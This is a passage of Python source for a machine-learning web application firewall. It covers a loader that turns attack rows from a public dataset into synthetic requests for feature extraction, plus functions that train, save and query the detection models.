    _POST_ENDPOINTS = ['/login', '/api/v1/submit', '/comment', '/checkout',
                       '/api/v1/update', '/form', '/api/v1/search']
    _PARAMS = ['q', 'id', 'search', 'query', 'input', 'data', 'value',
               'name', 'filter', 'term', 'keyword', 'text', 'param']

    def __init__(self, feature_extractor: FeatureExtractor):
        self.fx = feature_extractor
        self._rng = random.Random(7)

    # --- Format classifier -----------------------------------------------------------

    @staticmethod
    def _classify(sentence: str) -> str:
        s = sentence.strip()
        if (s.startswith('Accept:') or s.startswith('Content-') or
                s.startswith('Host:') or s.startswith('Cache-Control:')):
            return 'http_header_modern'
        if s.startswith(('GET,', 'POST,', 'HEAD,', 'PUT,', 'DELETE,')):
            return 'http_csic'
        return 'raw_payload'  # covers both raw_payload and plain_text

    # --- Format-specific extractors --------------------------------------------------

    def _process_header_modern(self, sentence: str) -> Optional[Tuple[str, str, Dict]]:
        """Parse newline-separated HTTP headers into (url, body, headers)."""
        headers: Dict[str, str] = {}
        values = []
        for line in sentence.split('\n'):
            line = line.strip()
            if not line:
                continue
            if ': ' in line:
                name, _, val = line.partition(': ')
                headers[name.strip().lower()] = val.strip()
                values.append(val.strip())
            else:
                values.append(line)
        # Concatenate all header values as surrogate body so the feature
        # extractor sees the injected payload (e.g. SQLi in User-Agent)
        body = ' '.join(values)
        url = 'http://target.local/api/v1/resource'
        return url, body, headers

    def _process_raw_payload(self, payload: str) -> List[Tuple[str, str, str, Dict]]:
        """Wrap a raw payload in synthetic GET and POST requests."""
        param = self._rng.choice(self._PARAMS)
        endpoint_get = self._rng.choice(self._GET_ENDPOINTS)
        endpoint_post = self._rng.choice(self._POST_ENDPOINTS)
        return [
            ('GET',  f'http://target.local{endpoint_get}?{param}={payload}', '', {}),
            ('POST', f'http://target.local{endpoint_post}',
             f'{param}={payload}', {'Content-Type': 'application/x-www-form-urlencoded'}),
        ]

    # --- Public API ------------------------------------------------------------------

    def load(self, csv_path: str, max_rows: Optional[int] = None) -> Tuple[np.ndarray, np.ndarray]:
        """
        Load the YangYang dataset and extract features for attack samples only.

        Args:
            csv_path: Path to the downloaded dataset.csv
            max_rows: Optional cap on rows processed (for quick tests)

        Returns:
            (X, y) — all attack samples (y=1). No normal samples are returned;
            callers supply normals from CSIC/HttpParams.
        """
        X: List[np.ndarray] = []
        y_list: List[int] = []
        skipped = 0

        with open(csv_path, 'r', encoding='utf-8-sig', errors='ignore') as f:
            reader = csv.DictReader(f)
            for i, row in enumerate(reader):
                if max_rows and i >= max_rows:
                    break
                try:
                    label = int(row.get('Label', '0').strip())
                except Exception:
                    continue

                # Only process attack rows; skip normals entirely
                if label != 1:
                    continue

                sentence = row.get('Sentence', '').strip()
                if not sentence:
                    continue

                fmt = self._classify(sentence)

                # CSIC rows already covered by CSICDataLoader — skip
                if fmt == 'http_csic':
                    continue

                try:
                    if fmt == 'http_header_modern':
                        result = self._process_header_modern(sentence)
                        if result:
                            url, body, headers = result
                            feats = self.fx.extract_features(url, body, headers, 'GET')
                            X.append(feats)
                            y_list.append(1)
                    else:  # raw_payload / plain_text
                        for method, url, body, headers in self._process_raw_payload(sentence):
                            feats = self.fx.extract_features(url, body, headers, method)
                            X.append(feats)
                            y_list.append(1)
                except Exception:
                    skipped += 1
                    continue

        log.info(
            f"YangYangDataLoader: {len(X):,} attack feature vectors from {csv_path} "
            f"(skipped {skipped} errors)"
        )
        if not X:
            return np.empty((0, 0), dtype=np.float32), np.empty(0, dtype=np.int32)
        return np.vstack(X).astype(np.float32), np.array(y_list, dtype=np.int32)


# ==================== GLOBAL INSTANCE ====================

_global_engine = BeeWAFMLEngine()


def get_engine() -> BeeWAFMLEngine:
    """Get the global ML engine instance."""
    return _global_engine


def train_from_csic(csv_path: str, save_path: str = None, augment: bool = False) -> Dict[str, Any]:
    """
    Train the ML engine from CSIC dataset.

    Args:
        csv_path:  Path to CSIC CSV file
        save_path: Path to save trained models
        augment:   If True, merge synthetic modern-attack samples from
                   ModernAttackSynthesizer before training

    Returns:
        Training statistics
    """
    engine = get_engine()
    loader = CSICDataLoader(engine.feature_extractor)

    log.info(f"Loading CSIC data from {csv_path}...")
    X, y = loader.load(csv_path)

    if len(X) == 0:
        return {'ok': False, 'error': 'No data loaded'}

    log.info(f"Loaded {len(X)} samples ({np.sum(y)} attacks, {len(y) - np.sum(y)} normal)")

    if augment:
        synth = ModernAttackSynthesizer(engine.feature_extractor)
        X_syn, y_syn = synth.generate()
        X = np.vstack([X, X_syn])
        y = np.concatenate([y, y_syn])
        log.info(f"After augmentation: {len(X)} samples total "
                 f"({np.sum(y)} attacks, {len(y) - np.sum(y)} normal)")

    stats = engine.train(X, y)

    if save_path and stats.get('ok'):
        engine.save(save_path)

    return stats


def train_from_multi(
    csic_path: str,
    httpparams_path: Optional[str] = None,
    yangyang_path: Optional[str] = None,
    save_path: Optional[str] = None,
    augment: bool = False,
) -> Dict[str, Any]:
    """
    Train on CSIC 2010 + optionally HttpParamsDataset + YangYang + synthetic augmentation.

    Args:
        csic_path:       Path to CSIC CSV
        httpparams_path: Path to HttpParamsDataset CSV (Morzeux/HttpParamsDataset)
        yangyang_path:   Path to YangYang-Research web-attack-detection dataset.csv
                         (~162 MB, 625K rows — only attack rows are extracted, ~270K)
        save_path:       Path to save trained models
        augment:         Also add ModernAttackSynthesizer synthetic samples

    Returns:
        Training statistics dict
    """
    engine = get_engine()

    # --- CSIC (normals + attacks, full HTTP context) ---
    log.info(f"Loading CSIC data from {csic_path}...")
    X, y = CSICDataLoader(engine.feature_extractor).load(csic_path)
    if len(X) == 0:
        return {'ok': False, 'error': 'No CSIC data loaded'}
    log.info(f"CSIC: {len(X):,} samples ({int(np.sum(y)):,} attacks, {len(y)-int(np.sum(y)):,} normal)")

    # --- HttpParamsDataset (additional SQLi/XSS/CMDI/path-traversal payloads) ---
    if httpparams_path and os.path.exists(httpparams_path):
        X_hp, y_hp = HttpParamsDataLoader(engine.feature_extractor).load(httpparams_path)
        if len(X_hp) > 0:
            X = np.vstack([X, X_hp])
            y = np.concatenate([y, y_hp])
            log.info(f"After HttpParams merge: {len(X):,} samples "
                     f"({int(np.sum(y)):,} attacks, {len(y)-int(np.sum(y)):,} normal)")

    # --- YangYang dataset (modern attack vectors: header injection, encoded traversal, etc.) ---
    if yangyang_path and os.path.exists(yangyang_path):
        X_yy, y_yy = YangYangDataLoader(engine.feature_extractor).load(yangyang_path)
        if len(X_yy) > 0:
            # Cap YangYang attacks to keep class imbalance manageable (~65-70% attack ratio)
            _yy_cap = 100_000
            if len(X_yy) > _yy_cap:
                idx = np.random.default_rng(42).choice(len(X_yy), _yy_cap, replace=False)
                X_yy, y_yy = X_yy[idx], y_yy[idx]
                log.info(f"YangYang capped to {_yy_cap:,} attack samples (was {len(idx):,}+)")
            X = np.vstack([X, X_yy])
            y = np.concatenate([y, y_yy])
            log.info(f"After YangYang merge: {len(X):,} samples "
                     f"({int(np.sum(y)):,} attacks, {len(y)-int(np.sum(y)):,} normal)")

    # --- Synthetic augmentation (SSRF, NoSQL, SSTI, Log4Shell, etc.) ---
    if augment:
        X_syn, y_syn = ModernAttackSynthesizer(engine.feature_extractor).generate()
        X = np.vstack([X, X_syn])
        y = np.concatenate([y, y_syn])
        log.info(f"After synthetic augmentation: {len(X):,} samples "
                 f"({int(np.sum(y)):,} attacks, {len(y)-int(np.sum(y)):,} normal)")

    stats = engine.train(X, y)
    if save_path and stats.get('ok'):
        engine.save(save_path)
    return stats


def load_engine(path: str) -> bool:
    """Load the ML engine from disk."""
    return _global_engine.load(path)


def predict_request(url: str, body: str, headers: Dict[str, str],
                   method: str = 'GET') -> Dict[str, Any]:
    """
    Predict if a request is an attack using the global engine.
    
    Returns prediction dict with:
    - is_attack: bool
    - attack_score: float (0-1)
    - model_scores: dict of individual model scores
    - attack_type: predicted attack type
    """
    return _global_engine.predict(url, body, headers, method)


def is_attack(url: str, body: str, headers: Dict[str, str]) -> bool:
    """Simple interface for WAF middleware - returns True if attack detected."""
    result = predict_request(url, body, headers)
    return result.get('is_attack', False)


# ── Lifecycle helpers (used by main.py and fp_dashboard.py) ──────────────────

def get_lifecycle_mode() -> str:
    return _global_engine.lifecycle_mode


def set_lifecycle_mode(mode: str) -> None:
    """Switch lifecycle mode. mode must be 'observation' or 'active'."""
    if mode not in ("observation", "active"):
        raise ValueError(f"Invalid lifecycle mode: {mode}")
    _global_engine.lifecycle_mode = mode
    log.info("ML lifecycle mode → %s", mode)


def collect_sample(url: str, body: str, headers: Dict,
                   method: str, label: int, reason: str = None) -> None:
    _global_engine.collect_sample(url, body, headers, method, label, reason)


def get_dataset_stats() -> Dict[str, Any]:
    return _global_engine.get_dataset_stats()


def train_from_dataset(save_path: str = None) -> Dict[str, Any]:
    return _global_engine.train_from_dataset(save_path)


def save_dataset(path: str) -> bool:
    return _global_engine.save_dataset(path)


def load_dataset(path: str) -> int:
    return _global_engine.load_dataset(path)


def clear_dataset() -> int:
    return _global_engine.clear_dataset()


if __name__ == '__main__':
    import argparse
    
    parser = argparse.ArgumentParser(description='BeeWAF ML Engine')
    parser.add_argument('--train', help='Path to CSIC CSV file for training')
    parser.add_argument('--save', help='Path to save trained models', 
                       default='models/ml_engine.pkl')
    parser.add_argument('--load', help='Path to load trained models')
    parser.add_argument('--test', help='Test URL to predict')
    
    args = parser.parse_args()
    
    logging.basicConfig(level=logging.INFO)
    
    if args.train:
        stats = train_from_csic(args.train, args.save)
        print(json.dumps(stats, indent=2, default=str))
    
    elif args.load:
        if load_engine(args.load):
            print("Models loaded successfully")
            if args.test:
                result = predict_request(args.test, '', {})
                print(json.dumps(result, indent=2))
        else:
            print("Failed to load models")
